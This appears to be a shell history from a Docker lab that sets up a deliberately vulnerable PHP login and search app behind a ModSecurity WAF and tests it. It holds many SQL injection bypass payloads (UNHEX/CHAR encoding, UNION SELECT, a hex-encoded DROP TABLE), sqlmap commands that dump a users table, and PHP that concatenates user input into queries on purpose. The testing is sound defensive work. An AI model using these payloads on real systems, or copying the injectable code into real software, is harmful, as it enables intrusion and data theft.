rm hex-sqli-bypass-test.txt 
nano working-hex-bypass.txt 
rm working-hex-bypass.txt 
# ทดสอบด้วย comment syntax ที่ถูกต้อง
cat >> corrected-hex-bypass.txt << 'EOF'

1. USING MYSQL UNHEX() FUNCTION WITH PROPER COMMENTS
====================================================

Test 1.1: UNHEX with -- comment (with space)
Payload: admin' OR UNHEX('61646d696e')=username-- 
Explanation: UNHEX('61646d696e') decodes to 'admin'
EOF

echo -n "Result: " >> corrected-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=admin' OR UNHEX('61646d696e')=username-- &password=test"   -w "Status: %{http_code}\n" >> corrected-hex-bypass.txt
cat >> corrected-hex-bypass.txt << 'EOF'

Test 1.2: UNHEX with # comment
Payload: admin' OR UNHEX('61646d696e')=username#
Explanation: Using # for comment (no space needed)
EOF

echo -n "Result: " >> corrected-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=admin' OR UNHEX('61646d696e')=username#&password=test"   -w "Status: %{http_code}\n" >> corrected-hex-bypass.txt
cat >> corrected-hex-bypass.txt << 'EOF'

2. USING MYSQL CHAR() FUNCTION WITH PROPER COMMENTS
===================================================

Test 2.1: CHAR with -- comment
Payload: ' OR CHAR(97,100,109,105,110)=username-- 
Explanation: CHAR(97,100,109,105,110) = 'admin'
EOF

echo -n "Result: " >> corrected-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=' OR CHAR(97,100,109,105,110)=username-- &password=test"   -w "Status: %{http_code}\n" >> corrected-hex-bypass.txt
cat >> corrected-hex-bypass.txt << 'EOF'

Test 2.2: CHAR with UNION and # comment
Payload: ' OR 1=1 UNION SELECT CHAR(117,115,101,114,115),2#
Explanation: CHAR(117,115,101,114,115) = 'users'
EOF

echo -n "Result: " >> corrected-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=' OR 1=1 UNION SELECT CHAR(117,115,101,114,115),2#&password=test"   -w "Status: %{http_code}\n" >> corrected-hex-bypass.txt
cat >> corrected-hex-bypass.txt << 'EOF'

3. ALTERNATIVE HEX BYPASS WITHOUT COMMENTS
==========================================

Test 3.1: Using OR condition without comments
Payload: admin' OR UNHEX('61646d696e')=username OR '1'='1
Explanation: No comments needed, just additional true condition
EOF

echo -n "Result: " >> corrected-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=admin' OR UNHEX('61646d696e')=username OR '1'='1&password=test"   -w "Status: %{http_code}\n" >> corrected-hex-bypass.txt
cat >> corrected-hex-bypass.txt << 'EOF'

Test 3.2: Simple hex comparison
Payload: ' OR UNHEX('31')=UNHEX('31') OR '1'='1
Explanation: UNHEX('31') = '1', comparing 1=1
EOF

echo -n "Result: " >> corrected-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   -d "username=' OR UNHEX('31')=UNHEX('31') OR '1'='1&password=test"   -w "Status: %{http_code}\n" >> corrected-hex-bypass.txt
cat >> corrected-hex-bypass.txt << 'EOF'

4. SEARCH FUNCTION BYPASS WITH PROPER SYNTAX
============================================

Test 4.1: Search with UNHEX and comment
Payload: test' UNION SELECT UNHEX('7761665F74657374'),2-- 
Explanation: UNHEX('7761665F74657374') = 'waf_test'
EOF

echo -n "Result: " >> corrected-hex-bypass.txt
curl -s "http://localhost:8080/products.php?search=test' UNION SELECT UNHEX('7761665F74657374'),2-- "   -w "Status: %{http_code}\n" >> corrected-hex-bypass.txt
cat >> corrected-hex-bypass.txt << 'EOF'

Test 4.2: Search with CHAR and comment
Payload: ' UNION SELECT CHAR(64,64,118,101,114,115,105,111,110),2-- 
Explanation: CHAR(64,64,118,101,114,115,105,111,110) = '@@version'
EOF

echo -n "Result: " >> corrected-hex-bypass.txt
curl -s "http://localhost:8080/products.php?search=' UNION SELECT CHAR(64,64,118,101,114,115,105,111,110),2-- "   -w "Status: %{http_code}\n" >> corrected-hex-bypass.txt
cat >> corrected-hex-bypass.txt << 'EOF'

5. URL ENCODED HEX BYPASS
=========================

Test 5.1: URL encoded hex payload
Original: admin' OR UNHEX('61646d696e')=username-- 
URL Encoded: admin%27%20OR%20UNHEX%28%2761646d696e%27%29%3Dusername--%20
EOF

echo -n "Result: " >> corrected-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   --data-urlencode "username=admin' OR UNHEX('61646d696e')=username-- "   -d "password=test"   -w "Status: %{http_code}\n" >> corrected-hex-bypass.txt
cat >> corrected-hex-bypass.txt << 'EOF'

Test 5.2: Mixed encoding with URL encode
Payload: ' OR CHAR(97,100,109,105,110)=username-- 
URL Encoded: %27%20OR%20CHAR%2897%2C100%2C109%2C105%2C110%29%3Dusername--%20
EOF

echo -n "Result: " >> corrected-hex-bypass.txt
curl -s -X POST http://localhost:8080/login.php   --data-urlencode "username=' OR CHAR(97,100,109,105,110)=username-- "   -d "password=test"   -w "Status: %{http_code}\n" >> corrected-hex-bypass.txt
clear
ls
nano corrected-hex-bypass.txt 
clear
ls
git init
git add .
git commit -m "third"
git push
claer
clear
ls
claer
clear
ls
clear
cd ..
mkdir test02
cd test02/
pwd
nano docker-compose.yaml
mkdir waf-nginx-crs
nano waf-nginx-crs/Dockerfile
nano waf-nginx-crs/nginx.conf
nano waf-nginx-crs/modsecurity.conf
mkdir web-server
nano web-server/Dockerfile
mkdir database
nano database/init.sql
nano web-server/config.php
nano web-server/search.php
sqlmap -u "http://localhost/search.php?q=test" --batch --risk=3 --level=5
sqlmap -u "http://localhost/search.php?q=test" --batch --dbs
clear
docker-compose down
sudo docker-compose down
clear
sudo docker-compose ps
sudo docker-compose up -d
clear
sudo docker-compose ps
clear
sqlmap -u "http://localhost/search.php?q=test" --batch --risk=3 --level=5
cat > docker-compose.yml << 'EOF'
version: '3.8'

services:
  waf:
    build: ./waf-nginx-crs
    ports:
      - "80:80"
    environment:
      - BACKEND_SERVER=web-server
    depends_on:
      - web-server
    volumes:
      - ./logs:/var/log/nginx
    networks:
      - waf-network

  web-server:
    build: ./web-server
    expose:
      - "80"
    environment:
      - DB_HOST=mysql
      - DB_USER=appuser
      - DB_PASSWORD=password
      - DB_NAME=testdb
    depends_on:
      - mysql
    networks:
      - waf-network

  mysql:
    image: mysql:8.0
    environment:
      - MYSQL_ROOT_PASSWORD=rootpassword
      - MYSQL_DATABASE=testdb
      - MYSQL_USER=appuser
      - MYSQL_PASSWORD=password
    volumes:
      - ./database/init.sql:/docker-entrypoint-initdb.d/init.sql
      - mysql_data:/var/lib/mysql
    networks:
      - waf-network

volumes:
  mysql_data:

networks:
  waf-network:
    driver: bridge
EOF

clear
ls
# สร้างโฟลเดอร์ต่างๆ
mkdir -p waf-nginx-crs web-server database scripts logs
# สร้าง Dockerfile สำหรับ WAF
cat > waf-nginx-crs/Dockerfile << 'EOF'
FROM nginx:1.24

RUN apt-get update && apt-get install -y \
    git \
    wget \
    curl \
    libmodsecurity3 \
    modsecurity-crs \
    && rm -rf /var/lib/apt/lists/*

# Download OWASP CRS
RUN git clone https://github.com/coreruleset/coreruleset /etc/nginx/crs

COPY nginx.conf /etc/nginx/nginx.conf
COPY modsecurity.conf /etc/nginx/modsecurity.conf

EXPOSE 80

CMD ["nginx", "-g", "daemon off;"]
EOF

# สร้าง nginx.conf
cat > waf-nginx-crs/nginx.conf << 'EOF'
events {
    worker_connections 1024;
}

http {
    include /etc/nginx/mime.types;
    default_type application/octet-stream;

    # ModSecurity configuration
    modsecurity on;
    modsecurity_rules_file /etc/nginx/modsecurity.conf;

    log_format main '$remote_addr - $remote_user [$time_local] "$request" '
                    '$status $body_bytes_sent "$http_referer" '
                    '"$http_user_agent" "$http_x_forwarded_for" '
                    '"$modsecurity_rule_message"';

    access_log /var/log/nginx/access.log main;
    error_log /var/log/nginx/error.log warn;

    upstream backend {
        server web-server:80;
    }

    server {
        listen 80;
        server_name localhost;

        modsecurity on;

        location / {
            proxy_pass http://backend;
            proxy_set_header Host $host;
            proxy_set_header X-Real-IP $remote_addr;
            proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
            proxy_set_header X-Forwarded-Proto $scheme;
        }
    }
}
EOF

# สร้าง modsecurity.conf
cat > waf-nginx-crs/modsecurity.conf << 'EOF'
SecRuleEngine On
SecAuditEngine RelevantOnly
SecAuditLog /var/log/nginx/modsec_audit.log
SecAuditLogParts ABCDEFGHIJKZ
SecDebugLog /var/log/nginx/modsec_debug.log
SecDebugLogLevel 3

# Include OWASP CRS rules
Include /etc/nginx/crs/crs-setup.conf
Include /etc/nginx/crs/rules/REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf
Include /etc/nginx/crs/rules/REQUEST-901-INITIALIZATION.conf
Include /etc/nginx/crs/rules/REQUEST-905-COMMON-EXCEPTIONS.conf
Include /etc/nginx/crs/rules/REQUEST-910-IP-REPUTATION.conf
Include /etc/nginx/crs/rules/REQUEST-911-METHOD-ENFORCEMENT.conf
Include /etc/nginx/crs/rules/REQUEST-912-DOS-PROTECTION.conf
Include /etc/nginx/crs/rules/REQUEST-913-SCANNER-DETECTION.conf
Include /etc/nginx/crs/rules/REQUEST-920-PROTOCOL-ENFORCEMENT.conf
Include /etc/nginx/crs/rules/REQUEST-921-PROTOCOL-ATTACK.conf
Include /etc/nginx/crs/rules/REQUEST-930-APPLICATION-ATTACK-LFI.conf
Include /etc/nginx/crs/rules/REQUEST-931-APPLICATION-ATTACK-RFI.conf
Include /etc/nginx/crs/rules/REQUEST-932-APPLICATION-ATTACK-RCE.conf
Include /etc/nginx/crs/rules/REQUEST-933-APPLICATION-ATTACK-PHP.conf
Include /etc/nginx/crs/rules/REQUEST-941-APPLICATION-ATTACK-XSS.conf
Include /etc/nginx/crs/rules/REQUEST-942-APPLICATION-ATTACK-SQLI.conf
Include /etc/nginx/crs/rules/REQUEST-943-APPLICATION-ATTACK-SESSION-FIXATION.conf
Include /etc/nginx/crs/rules/RESPONSE-950-DATA-LEAKAGES.conf
Include /etc/nginx/crs/rules/RESPONSE-951-DATA-LEAKAGES-SQL.conf
Include /etc/nginx/crs/rules/RESPONSE-952-DATA-LEAKAGES-PHP.conf
Include /etc/nginx/crs/rules/RESPONSE-953-DATA-LEAKAGES-IIS.conf
Include /etc/nginx/crs/rules/RESPONSE-959-BLOCKING-EVALUATION.conf
EOF

# สร้าง Dockerfile สำหรับ web server
cat > web-server/Dockerfile << 'EOF'
FROM php:8.1-apache

RUN docker-php-ext-install mysqli pdo pdo_mysql && \
    docker-php-ext-enable mysqli pdo_mysql

COPY . /var/www/html/

RUN chown -R www-data:www-data /var/www/html && \
    chmod -R 755 /var/www/html

EXPOSE 80

CMD ["apache2-foreground"]
EOF

# สร้าง index.php
cat > web-server/index.php << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <title>Test Web Application</title>
    <style>
        body { font-family: Arial, sans-serif; margin: 40px; }
        .container { max-width: 800px; margin: 0 auto; }
        .form-group { margin: 15px 0; }
        input[type="text"], input[type="password"] { padding: 8px; width: 200px; }
        input[type="submit"] { padding: 10px 20px; background: #007cba; color: white; border: none; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <h1>Welcome to Test Web Application</h1>
        
        <div class="form-group">
            <h2>Login Form</h2>
            <form action="login.php" method="POST">
                Username: <input type="text" name="username"><br>
                Password: <input type="password" name="password"><br>
                <input type="submit" value="Login">
            </form>
        </div>
        
        <div class="form-group">
            <h2>Search Products</h2>
            <form action="search.php" method="GET">
                Search: <input type="text" name="q">
                <input type="submit" value="Search">
            </form>
        </div>
        
        <div class="form-group">
            <h2>User Profile</h2>
            <form action="user_profile.php" method="GET">
                User ID: <input type="text" name="id">
                <input type="submit" value="View Profile">
            </form>
        </div>
    </div>
</body>
</html>
EOF

# สร้าง search.php (มีช่องโหว่ SQL Injection)
cat > web-server/search.php << 'EOF'
<?php
$servername = "mysql";
$username = "appuser";
$password = "password";
$dbname = "testdb";

// Create connection
$conn = new mysqli($servername, $username, $password, $dbname);

// Check connection
if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error);
}

$search = $_GET['q'] ?? '';

echo "<!DOCTYPE html>
<html>
<head>
    <title>Search Results</title>
    <style>
        body { font-family: Arial, sans-serif; margin: 40px; }
        .result { background: #f5f5f5; padding: 10px; margin: 5px 0; }
        .sql { background: #eee; padding: 10px; margin: 10px 0; font-family: monospace; }
    </style>
</head>
<body>
    <h1>Product Search</h1>
    <a href='index.php'>← Back to Home</a>
    <form method='GET'>
        <input type='text' name='q' value='" . htmlspecialchars($search) . "' placeholder='Search products...'>
        <input type='submit' value='Search'>
    </form>";

if (!empty($search)) {
    // VULNERABLE SQL QUERY - for testing purposes
    $sql = "SELECT * FROM products WHERE name LIKE '%$search%' OR description LIKE '%$search%'";
    
    echo "<div class='sql'><strong>Generated SQL:</strong><br>" . htmlspecialchars($sql) . "</div>";
    
    $result = $conn->query($sql);
    
    if ($result) {
        if ($result->num_rows > 0) {
            echo "<h3>Search Results (" . $result->num_rows . " products found):</h3>";
            while($row = $result->fetch_assoc()) {
                echo "<div class='result'>
                        <strong>" . htmlspecialchars($row["name"]) . "</strong><br>
                        Price: $" . $row["price"] . "<br>
                        Category: " . htmlspecialchars($row["category"]) . "<br>
                        Description: " . htmlspecialchars($row["description"]) . "
                      </div>";
            }
        } else {
            echo "<p>No products found.</p>";
        }
    } else {
        echo "<p>Database error: " . $conn->error . "</p>";
    }
}

$conn->close();
echo "</body></html>";
?>
EOF

# สร้าง login.php
cat > web-server/login.php << 'EOF'
<?php
$servername = "mysql";
$username = "appuser";
$password = "password";
$dbname = "testdb";

// Create connection
$conn = new mysqli($servername, $username, $password, $dbname);

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $user = $_POST['username'] ?? '';
    $pass = $_POST['password'] ?? '';
    
    echo "<!DOCTYPE html>
    <html>
    <head>
        <title>Login Result</title>
        <style>
            body { font-family: Arial, sans-serif; margin: 40px; }
            .success { color: green; }
            .error { color: red; }
            .sql { background: #eee; padding: 10px; margin: 10px 0; font-family: monospace; }
        </style>
    </head>
    <body>
        <h1>Login Attempt</h1>
        <a href='index.php'>← Back to Home</a>
        <p><strong>Username:</strong> " . htmlspecialchars($user) . "</p>";
    
    // Vulnerable SQL for testing
    $sql = "SELECT * FROM users WHERE username = '$user' AND password = '$pass'";
    echo "<div class='sql'><strong>Generated SQL:</strong><br>" . htmlspecialchars($sql) . "</div>";
    
    $result = $conn->query($sql);
    
    if ($result && $result->num_rows > 0) {
        echo "<p class='success'>Login successful!</p>";
        $user_data = $result->fetch_assoc();
        echo "<p>Welcome, " . htmlspecialchars($user_data['full_name']) . "!</p>";
    } else {
        echo "<p class='error'>Login failed! Invalid username or password.</p>";
    }
    
    echo "</body></html>";
} else {
    header("Location: index.php");
    exit();
}

$conn->close();
?>
EOF

# สร้าง init.sql
cat > database/init.sql << 'EOF'
CREATE DATABASE IF NOT EXISTS testdb;
USE testdb;

CREATE TABLE users (
    id INT AUTO_INCREMENT PRIMARY KEY,
    username VARCHAR(50) NOT NULL UNIQUE,
    password VARCHAR(255) NOT NULL,
    email VARCHAR(100),
    full_name VARCHAR(100),
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
);

CREATE TABLE products (
    id INT AUTO_INCREMENT PRIMARY KEY,
    name VARCHAR(100) NOT NULL,
    price DECIMAL(10,2),
    description TEXT,
    category VARCHAR(50)
);

INSERT INTO users (username, password, email, full_name) VALUES 
('admin', 'admin123', 'admin@example.com', 'System Administrator'),
('john_doe', 'password123', 'john@example.com', 'John Doe'),
('jane_smith', 'secret456', 'jane@example.com', 'Jane Smith');

INSERT INTO products (name, price, description, category) VALUES
('Gaming Laptop', 1500.00, 'High performance gaming laptop', 'Electronics'),
('Wireless Mouse', 25.50, 'Ergonomic wireless mouse', 'Accessories'),
('Mechanical Keyboard', 75.00, 'RGB mechanical keyboard', 'Accessories'),
('Monitor 24inch', 300.00, 'Full HD monitor', 'Electronics'),
('Webcam', 45.00, '1080p webcam', 'Accessories');
EOF

# สร้าง script สำหรับทดสอบ SQLMap
cat > scripts/test_sqlmap.sh << 'EOF'
#!/bin/bash
echo "=== Testing SQLMap against WAF ==="
echo "Target: http://localhost/search.php?q=test"
echo ""

# Test basic SQL injection detection
echo "1. Testing basic SQL injection..."
sqlmap -u "http://localhost/search.php?q=test" --batch --risk=3 --level=1 --timeout=10

echo ""
echo "2. Testing with random agent..."
sqlmap -u "http://localhost/search.php?q=test" --batch --random-agent --timeout=10

echo ""
echo "SQLMap testing completed. Check WAF logs for detection events."
EOF

chmod +x scripts/test_sqlmap.sh
# สร้าง script สำหรับทดสอบ Hex Bypass
cat > scripts/test_hex_bypass.sh << 'EOF'
#!/bin/bash
echo "=== Testing Hex Encoding Bypass Attempts ==="
echo ""

# Hex encoding of SQL injection payloads
echo "1. Testing Hex encoded UNION SELECT..."
curl -s -G "http://localhost/search.php" \
  --data-urlencode "q=test%20%55%4e%49%4f%4e%20%53%45%4c%45%43%54%20%31%2c%32%2c%33" \
  -w "HTTP Status: %{http_code}\n"

echo ""
echo "2. Testing Hex encoded DROP TABLE..."
curl -s -G "http://localhost/search.php" \
  --data-urlencode "q=test%20%3b%20%44%52%4f%50%20%54%41%42%4c%45%20%75%73%65%72%73%20%3b%20" \
  -w "HTTP Status: %{http_code}\n"

echo ""
echo "3. Testing OR 1=1 in Hex..."
curl -s -G "http://localhost/search.php" \
  --data-urlencode "q=test%27%20%4f%52%20%27%31%27%3d%27%31" \
  -w "HTTP Status: %{http_code}\n"
EOF

chmod +x scripts/test_hex_bypass.sh
sudo docker-compose down
docker-compose up --build -d
cd ~/test02
[200~rm docker-compose.yaml~
rm docker-compose.yaml
sudo docker-compose down
sudo docker-compose up --build -d
sleep 30
sudo docker-compose ps
clear
ls
# ทดสอบเบื้องต้น
echo "=== Testing Basic Functionality ==="
curl -s "http://localhost/search.php?q=laptop" | grep -i "search results" || echo "Search not working"
# 1. ทดสอบ SQLMap
echo -e "\n=== TEST 1: SQLMap SQL Injection Test ==="
sqlmap -u "http://localhost/search.php?q=test" --batch --risk=1 --level=1 --timeout=10
# 2. ทดสอบ Hex Bypass
echo -e "\n=== TEST 2: Hex Encoding Bypass Test ==="
curl -s -G "http://localhost/search.php"   --data-urlencode "q=test%20%55%4e%49%4f%4e%20%53%45%4c%45%43%54%20%31%2c%32%2c%33"   -w "HTTP Status: %{http_code}\n"
# 3. ทดสอบโหลดด้วย wrk (ถ้ามี wrk ติดตั้ง)
echo -e "\n=== TEST 3: Load Testing ==="
if command -v wrk &> /dev/null; then     wrk -t2 -c20 -d10s "http://localhost/index.php"; else     echo "wrk not installed, installing...";     sudo apt update && sudo apt install -y wrk;     wrk -t2 -c20 -d10s "http://localhost/index.php"; fi
# 4. ตรวจสอบ Logs
echo -e "\n=== WAF Logs ==="
sudo docker-compose logs waf --tail=20
clear
ls
sudo docker-compose down
sudo tee waf-nginx-crs/Dockerfile > /dev/null << 'EOF'
FROM owasp/modsecurity-crs:nginx-1.24

# Copy custom configuration
COPY nginx.conf /etc/nginx/nginx.conf
COPY modsecurity.conf /etc/nginx/modsecurity.conf

EXPOSE 80

CMD ["nginx", "-g", "daemon off;"]
EOF

# สร้าง nginx.conf ใหม่ (ไม่มี modsecurity directive)
sudo tee waf-nginx-crs/nginx.conf > /dev/null << 'EOF'
events {
    worker_connections 1024;
}

http {
    include /etc/nginx/mime.types;
    default_type application/octet-stream;

    # Basic logging
    log_format main '$remote_addr - $remote_user [$time_local] "$request" '
                    '$status $body_bytes_sent "$http_referer" '
                    '"$http_user_agent" "$http_x_forwarded_for" '
                    '"$modsecurity_rule_message"';

    access_log /var/log/nginx/access.log main;
    error_log /var/log/nginx/error.log warn;

    upstream backend {
        server web-server:80;
    }

    server {
        listen 80;
        server_name localhost;

        location / {
            proxy_pass http://backend;
            proxy_set_header Host $host;
            proxy_set_header X-Real-IP $remote_addr;
            proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
            proxy_set_header X-Forwarded-Proto $scheme;
        }
    }
}
EOF

# สร้าง modsecurity.conf ใหม่
sudo tee waf-nginx-crs/modsecurity.conf > /dev/null << 'EOF'
SecRuleEngine On
SecAuditEngine RelevantOnly
SecAuditLog /var/log/nginx/modsec_audit.log
SecAuditLogParts ABCDEFGHIJKZ
SecDebugLog /var/log/nginx/modsec_debug.log
SecDebugLogLevel 3

# Include OWASP CRS
Include /etc/modsecurity.d/owasp-crs/crs-setup.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-901-INITIALIZATION.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-905-COMMON-EXCEPTIONS.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-910-IP-REPUTATION.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-911-METHOD-ENFORCEMENT.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-912-DOS-PROTECTION.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-913-SCANNER-DETECTION.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-920-PROTOCOL-ENFORCEMENT.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-921-PROTOCOL-ATTACK.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-930-APPLICATION-ATTACK-LFI.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-931-APPLICATION-ATTACK-RFI.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-932-APPLICATION-ATTACK-RCE.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-933-APPLICATION-ATTACK-PHP.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-941-APPLICATION-ATTACK-XSS.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-942-APPLICATION-ATTACK-SQLI.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-943-APPLICATION-ATTACK-SESSION-FIXATION.conf
Include /etc/modsecurity.d/owasp-crs/rules/RESPONSE-950-DATA-LEAKAGES.conf
Include /etc/modsecurity.d/owasp-crs/rules/RESPONSE-951-DATA-LEAKAGES-SQL.conf
Include /etc/modsecurity.d/owasp-crs/rules/RESPONSE-952-DATA-LEAKAGES-PHP.conf
Include /etc/modsecurity.d/owasp-crs/rules/RESPONSE-953-DATA-LEAKAGES-IIS.conf
Include /etc/modsecurity.d/owasp-crs/rules/RESPONSE-959-BLOCKING-EVALUATION.conf
EOF

[200~sudo docker-compose up --build -d~
sudo docker-compose up --build -d
sudo tee docker-compose.yml > /dev/null << 'EOF'
services:
  waf:
    image: owasp/modsecurity-crs:nginx
    ports:
      - "80:80"
    volumes:
      - ./nginx.conf:/etc/nginx/nginx.conf
      - ./modsecurity.conf:/etc/nginx/modsecurity.conf
      - ./logs:/var/log/nginx
    depends_on:
      - web-server
    networks:
      - waf-network

  web-server:
    build: ./web-server
    expose:
      - "80"
    environment:
      - DB_HOST=mysql
      - DB_USER=appuser
      - DB_PASSWORD=password
      - DB_NAME=testdb
    depends_on:
      - mysql
    networks:
      - waf-network

  mysql:
    image: mysql:8.0
    environment:
      - MYSQL_ROOT_PASSWORD=rootpassword
      - MYSQL_DATABASE=testdb
      - MYSQL_USER=appuser
      - MYSQL_PASSWORD=password
    volumes:
      - ./database/init.sql:/docker-entrypoint-initdb.d/init.sql
      - mysql_data:/var/lib/mysql
    networks:
      - waf-network

volumes:
  mysql_data:

networks:
  waf-network:
    driver: bridge
EOF

# สร้าง nginx.conf
sudo tee nginx.conf > /dev/null << 'EOF'
events {
    worker_connections 1024;
}

http {
    include /etc/nginx/mime.types;
    default_type application/octet-stream;

    log_format main '$remote_addr - $remote_user [$time_local] "$request" '
                    '$status $body_bytes_sent "$http_referer" '
                    '"$http_user_agent" "$http_x_forwarded_for"';

    access_log /var/log/nginx/access.log main;
    error_log /var/log/nginx/error.log warn;

    upstream backend {
        server web-server:80;
    }

    server {
        listen 80;
        server_name localhost;

        # ModSecurity configuration
        modsecurity on;
        modsecurity_rules_file /etc/nginx/modsecurity.conf;

        location / {
            proxy_pass http://backend;
            proxy_set_header Host $host;
            proxy_set_header X-Real-IP $remote_addr;
            proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
            proxy_set_header X-Forwarded-Proto $scheme;
        }
    }
}
EOF

# สร้าง modsecurity.conf
sudo tee modsecurity.conf > /dev/null << 'EOF'
SecRuleEngine On
SecAuditEngine RelevantOnly
SecAuditLog /var/log/nginx/modsec_audit.log
SecAuditLogParts ABCDEFGHIJKZ
SecDebugLog /var/log/nginx/modsec_debug.log
SecDebugLogLevel 3

# Include OWASP CRS
Include /etc/modsecurity.d/owasp-crs/crs-setup.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-901-INITIALIZATION.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-905-COMMON-EXCEPTIONS.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-910-IP-REPUTATION.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-911-METHOD-ENFORCEMENT.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-912-DOS-PROTECTION.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-913-SCANNER-DETECTION.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-920-PROTOCOL-ENFORCEMENT.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-921-PROTOCOL-ATTACK.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-930-APPLICATION-ATTACK-LFI.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-931-APPLICATION-ATTACK-RFI.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-932-APPLICATION-ATTACK-RCE.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-933-APPLICATION-ATTACK-PHP.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-941-APPLICATION-ATTACK-XSS.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-942-APPLICATION-ATTACK-SQLI.conf
Include /etc/modsecurity.d/owasp-crs/rules/REQUEST-943-APPLICATION-ATTACK-SESSION-FIXATION.conf
Include /etc/modsecurity.d/owasp-crs/rules/RESPONSE-950-DATA-LEAKAGES.conf
Include /etc/modsecurity.d/owasp-crs/rules/RESPONSE-951-DATA-LEAKAGES-SQL.conf
Include /etc/modsecurity.d/owasp-crs/rules/RESPONSE-952-DATA-LEAKAGES-PHP.conf
Include /etc/modsecurity.d/owasp-crs/rules/RESPONSE-953-DATA-LEAKAGES-IIS.conf
Include /etc/modsecurity.d/owasp-crs/rules/RESPONSE-959-BLOCKING-EVALUATION.conf
EOF

clear
ls
clear
ls
cd WAF-System/
สห
ls
cd waf-nginx-crs/
ls
clear
cd ..
mkdir waf
cd waf/
mkdir waf-nginx-crs
mkdir web-server
cd waf-nginx-crs/
nano Dockerfile
nano nginx.conf
cd ..
cd web-server/
nano Dockerfile
nano nginx.conf
cd ..
ls
nano docker-compose.yaml
sudo docker-compose ps
sudo docker-compose up -d
clear
sudo docker-compose ps
sudo docker-compose log
clear
sudo docker-compose logs

sqlmap -u "http://target.com/login" --data="username=admin&password=test" --dbs
sudo docker-compose logs
clear
sqlmap -u "http://target.com/login" --data="username=admin&password=test" --dbs
clear
sudo docker-compose ps
claer
clear
sudo docker logs waf_crs_front
clear
nano request.txt
sqlmap -r request.txt --level=3 --risk=2 --batch
sudo docker logs waf_crs_front
sqlmap -r request.txt --dbs --batch
sqlmap -r request.txt -D studentdb --tables --batch
sqlmap -r request.txt -D studentdb -T users --dump --batch
nano request.txt
sudo docker logs waf_crs_front
curl -X POST http://localhost:8088/login   -d "username=0x27204f52202731273d2731272d2d&password=test"
sudo docker logs waf_crs_front
clear
curl -X POST http://localhost:8088/login   -d "username=UNHEX('27204f52202731273d2731272d2d')&password=test"
sudo docker logs waf_crs_front
clear
curl -X POST http://localhost:8088/login   -d "username=' OR '1'='1'--&password=test"
curl -X POST http://localhost:8088/login   -d "username=0x27204f52202731273d2731272d2d&password=test"
curl -X POST http://localhost:8088/login   -d "username=UNHEX('27204f52202731273d2731272d2d')&password=test"
sudo docker logs waf_crs_front
clear
wrk -t12 -c100 -d1m --timeout 30s   -s wrk_script.lua   http://localhost:8088/login
clear
wrk -t4 -c100 -d60s url
wrk -t4 -c100 -d60s http://localhost:
sudo docker logs waf_crs_front
